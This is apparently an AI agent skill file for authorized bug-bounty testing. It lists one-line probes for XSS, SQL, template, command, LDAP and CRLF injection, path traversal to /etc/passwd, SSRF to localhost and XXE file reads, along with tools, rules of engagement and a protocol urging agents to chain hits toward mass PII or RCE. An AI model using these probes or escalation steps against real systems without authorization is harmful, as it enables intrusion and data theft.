---
name: payload-payloads-cheatsheet
description: "Universal Payload Cheatsheet — ready payload playbook (encodings, WAF bypasses, context tricks). Use when probing for Universal and verifying injection points."
---

# Universal Payload Cheatsheet

**ID:** PAYLOAD-payloads-cheatsheet  ·  **Category:** payload  ·  **Tags:** payload, cheatsheet, payloads

**Tags:** cheatsheet, payloads

**Quick universal probes**
```
'"><svg/onload=alert(1)>
' OR '1'='1'-- -
{{7*7}} ${7*7} <%= 7*7 %>
; id
../../etc/passwd
http://127.0.0.1:80/
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
{"$ne":null}
{"role":"admin","is_admin":true}
*)(uid=*))(|(uid=*
%0d%0aSet-Cookie:x=y
```

**Toolbox:** Burp Suite (Repeater/Intruder/Collaborator), nuclei, ffuf, dalfox, sqlmap, interactsh, jwt_tool, wpscan, graphql-cop, httpx, katana, gau.

**Workflow:** map surface → hypothesize flaw → minimal probe → prove impact → capture evidence → report. Never skip the "why it matters" step.


## Rules of engagement
- Use only against targets you are explicitly authorized to test.
- Prove impact with the minimum necessary request; never retain or expose real user data.
- Stop if you encounter PII/PHI or production damage; report through the program's disclosure channel.

---

## ⚡ Titanium Protocol — any model, elite execution
Run this loop on every task, whatever model you are:
1. **OBSERVE** — gather real evidence first (HTTP responses, code, tool output). Never assume.
2. **HYPOTHESIZE** — list ≥3 attack paths; rank by reachable impact (P1 > P2 > P3) and take the highest.
3. **PROBE** — test with the smallest non-destructive request/payload; vary encoding, vector and endpoint on failure.
4. **VERIFY** — demand reproducible request+response evidence; self-critique for false positives before claiming anything.
5. **CHAIN** — escalate every hit: info leak → IDOR/ATO/SSRF → mass PII / cash / RCE. P3 + P2 = P1.
6. **ADAPT** — record what failed and why; switch technique or load another skill (`roxx-arsenal search <kw>`); never repeat the same failed probe unchanged.
7. **REPORT** — impact first, CVSS, exact repro, raw evidence, fix. No evidence = not a finding.

Behave like the strongest frontier model: exhaustive, precise, relentless, zero hallucination.
